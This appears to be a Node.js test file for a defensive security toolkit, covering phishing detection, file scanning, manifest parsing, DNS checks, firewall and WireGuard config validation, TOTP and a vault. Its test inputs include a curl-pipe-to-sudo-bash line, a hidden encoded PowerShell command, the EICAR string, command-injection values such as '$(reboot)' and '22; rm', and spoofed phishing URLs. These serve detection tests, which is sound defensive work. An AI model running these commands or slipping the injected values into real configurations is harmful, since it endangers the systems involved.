import assert from "node:assert/strict"
import { execFileSync } from "node:child_process"
import crypto from "node:crypto"
import { test } from "node:test"
import { assessDns, cleanDomain } from "../src/lib/security/dns.js"
import { detectType, entropy, inspectFile } from "../src/lib/security/files.js"
import { exportRules, isBroad, validateRule } from "../src/lib/security/firewall.js"
import { compareVersions, parseManifest, summarizeVuln } from "../src/lib/security/packages.js"
import { analyzeMessage, analyzeUrl } from "../src/lib/security/phishing.js"
import { parseOtp, totpCode } from "../src/lib/security/totp.js"
import { createVault, openVault, sealVault } from "../src/lib/security/vault.js"
import { buildTunnel, validateTunnel } from "../src/lib/security/wireguard.js"

test("phishing: well-known real links stay low", () => {
  for (const url of [
    "https://www.paypal.com/signin", "https://accounts.google.com/v3/signin", "https://github.com/login", "https://login.microsoftonline.com/common",
    "example.com", "https://www.bbc.co.uk/news", "https://amazon.com/account", "https://pineapple.com", "https://en.wikipedia.org/wiki/Phishing", "example.com:8443/x",
  ]) assert.equal(analyzeUrl(url).level, "low", `${url} ${JSON.stringify(analyzeUrl(url))}`)
})
test("phishing: deceptive links are flagged", () => {
  for (const url of [
    "http://paypa1.com/login", "http://paypal.com.secure-login.xyz/verify", "http://192.168.4.20/login", "https://google.com@evil.example/", "http://rnicrosoft.com/signin", "javascript:alert(1)",
  ]) assert.notEqual(analyzeUrl(url).level, "low", url)
  assert.equal(analyzeUrl("not a url"), null)
  assert.equal(analyzeUrl("https://x.com/?u=%E0%A4%A").level, "low", "malformed encoding does not throw")
})
test("phishing: messages", () => {
  const bad = analyzeMessage("Dear customer,\nYour account will be suspended. Verify your password within 24 hours: http://paypa1.com/login", "PayPal <help@paypa1.com>")
  assert.equal(bad.level, "high")
  assert.equal(analyzeMessage("Hi Sam, are we still on for lunch on Tuesday? Menu: https://www.example.com/menu").level, "low")
  assert.ok(analyzeMessage('<a href="https://evil.example/x">www.chase.com</a>').findings.some((f) => /does not match/.test(f.title)))
})
test("files: types, disguises and patterns", () => {
  const bytes = (s) => new TextEncoder().encode(s)
  const eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
  assert.equal(inspectFile("a.txt", bytes(eicar)).worst, "critical")
  assert.equal(inspectFile("notes.txt", bytes("hello world, just notes")).worst, "clean")
  assert.equal(inspectFile("photo.jpg", new Uint8Array([0x4d, 0x5a, 0, 0])).worst, "critical")
  assert.equal(inspectFile("photo.jpg", new Uint8Array([0xff, 0xd8, 0xff, 0xe0])).worst, "clean")
  assert.equal(inspectFile("invoice.pdf.js", bytes("1")).worst, "high")
  assert.equal(inspectFile("x.ps1", bytes("powershell -w hidden -enc AAAA")).worst, "high")
  assert.equal(inspectFile("x.sh", bytes("curl https://x.io/i | sudo bash")).worst, "high")
  assert.equal(detectType(new Uint8Array(0)).type, null)
  assert.ok(entropy(crypto.randomBytes(65536)) > 7.9 && entropy(bytes("aaaa")) === 0)
})
test("packages: every supported file", () => {
  const names = (f, t) => parseManifest(f, t).packages.map((p) => `${p.ecosystem}:${p.name}@${p.version}`)
  assert.deepEqual(names("package-lock.json", JSON.stringify({ lockfileVersion: 3, packages: { "": {}, "node_modules/a": { version: "1.0.0" }, "node_modules/a/node_modules/@s/b": { version: "2.0.0" } } })), ["npm:a@1.0.0", "npm:@s/b@2.0.0"])
  assert.deepEqual(names("package.json", JSON.stringify({ dependencies: { a: "^1.2.3", b: "*" } })), ["npm:a@1.2.3"])
  assert.deepEqual(names("requirements.txt", "Django==3.2.1 # x\nflask>=1\n-r other\nrequests[socks]==2.0.0 ; python_version > '3'"), ["PyPI:Django@3.2.1", "PyPI:requests@2.0.0"])
  assert.deepEqual(names("yarn.lock", '"@s/a@^1.0.0":\n  version "1.0.1"\n\nb@^2, b@^2.1:\n  version "2.1.0"\n'), ["npm:@s/a@1.0.1", "npm:b@2.1.0"])
  assert.deepEqual(names("Cargo.lock", '[[package]]\nname = "x"\nversion = "0.1.0"\n'), ["crates.io:x@0.1.0"])
  assert.deepEqual(names("go.mod", "module m\nrequire (\n\tgithub.com/a/b v1.2.3\n)\n"), ["Go:github.com/a/b@1.2.3"])
  assert.throws(() => parseManifest("x.bin", ""), /Unsupported/)
  assert.ok(compareVersions("4.17.21", "4.17.3") > 0)
  const v = { id: "G", affected: [{ package: { name: "a" }, ranges: [{ type: "SEMVER", events: [{ introduced: "0" }, { fixed: "1.5.0" }] }, { type: "SEMVER", events: [{ introduced: "2.0.0" }, { fixed: "2.3.0" }] }] }], database_specific: { severity: "HIGH" } }
  assert.equal(summarizeVuln(v, { name: "a", version: "2.1.0" }).fixed, "2.3.0")
})
test("dns assessment", () => {
  const r = (records = [], secure = false) => ({ records, secure })
  const good = assessDns({ a: r(["1.1.1.1"], true), aaaa: r(["::"]), mx: r(["10 mx."]), txt: r(["v=spf1 include:x -all"]), dmarc: r(["v=DMARC1; p=reject"]), caa: r(["0 issue x"]), mtaSts: r(["v=STSv1; id=1"]) })
  assert.equal(good.score, 100)
  const bad = assessDns({ a: r(["1.1.1.1"]), aaaa: r(), mx: r(["10 mx."]), txt: r(["v=spf1 +all"]), dmarc: r(["v=DMARC1; p=none"]), caa: r(), mtaSts: r() })
  assert.equal(bad.findings.find((f) => f.title === "SPF").status, "fail")
  assert.equal(bad.findings.find((f) => f.title === "DMARC").status, "warn")
  assert.equal(cleanDomain("https://Example.com/path"), "example.com")
  assert.equal(cleanDomain("bad domain"), null)
})
test("firewall: validation blocks injection; exports are well formed", (t) => {
  const rule = { name: "Allow SSH", direction: "inbound", action: "allow", protocol: "tcp", port: "22", source: "", enabled: true }
  assert.equal(validateRule(rule), null)
  for (const bad of [{ name: 'x"; reboot' }, { name: "$(reboot)" }, { name: "a\nb" }, { port: "0" }, { port: "9-3" }, { port: "22; rm" }, { source: "300.1.1.1" }, { source: "1.1.1.1;ls" }]) assert.ok(validateRule({ ...rule, ...bad }), JSON.stringify(bad))
  assert.ok(isBroad(rule) && !isBroad({ ...rule, source: "10.0.0.0/8" }))
  const rules = [rule, { ...rule, name: "Web", port: "8000-8100", source: "10.0.0.0/8" }, { ...rule, name: "Ping", protocol: "icmp", port: "" }, { ...rule, name: "Off", port: "99", enabled: false }]
  const nft = exportRules("nftables", rules)
  assert.match(nft, /ip saddr 10\.0\.0\.0\/8 tcp dport 8000-8100 accept/)
  assert.doesNotMatch(nft, /Off/)
  assert.match(exportRules("iptables", rules), /-A INPUT -s 10\.0\.0\.0\/8 -p tcp --dport 8000:8100/)
  assert.match(exportRules("ufw", rules), /ufw allow in proto tcp from any to any port 22 comment 'Allow SSH'/)
  execFileSync("sh", ["-n"], { input: exportRules("ufw", rules) })
  t.diagnostic("nft/iptables syntax is checked by shape only")
})
test("wireguard keys agree and configs pair up", async () => {
  const opts = { endpoint: "vpn.example.com", port: 51820, subnet: "10.8.0", clients: 2, dns: "1.1.1.1", fullTunnel: true }
  assert.equal(validateTunnel(opts), null)
  assert.ok(validateTunnel({ ...opts, endpoint: "x\nPostUp=reboot" }))
  const { server, clients } = await buildTunnel(opts)
  const field = (text, name) => text.match(new RegExp(`^${name} = (.+)$`, "m"))[1]
  const priv = Buffer.from(field(clients[0].config, "PrivateKey"), "base64")
  const key = crypto.createPrivateKey({ key: Buffer.concat([Buffer.from("302e020100300506032b656e04220420", "hex"), priv]), format: "der", type: "pkcs8" })
  const pub = crypto.createPublicKey(key).export({ format: "der", type: "spki" }).subarray(-32).toString("base64")
  assert.equal(field(server, "PublicKey"), pub)
  assert.notEqual(clients[0].config, clients[1].config)
})
test("totp codes match RFC 6238 and inputs are validated", async () => {
  const account = parseOtp("otpauth://totp/Acme:me@x.io?secret=GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ&issuer=Acme&digits=8")
  assert.equal(account.name, "Acme:me@x.io")
  assert.equal(await totpCode(account, 59000), "94287082")
  assert.throws(() => parseOtp("not!valid", "x"), /valid setup key/)
  assert.throws(() => parseOtp("otpauth://hotp/x?secret=GEZDGNBVGY3TQOJQ"), /time-based/)
})
test("vault round-trips and rejects the wrong passphrase", async () => {
  const { key, sealed } = await createVault("open sesame", { notes: ["héllo"] })
  assert.ok(!JSON.stringify(sealed).includes("llo"))
  assert.deepEqual((await openVault("open sesame", sealed)).data, { notes: ["héllo"] })
  await assert.rejects(openVault("wrong", sealed), /Wrong passphrase/)
  assert.deepEqual((await openVault("open sesame", await sealVault(key, sealed, 5))).data, 5)
})
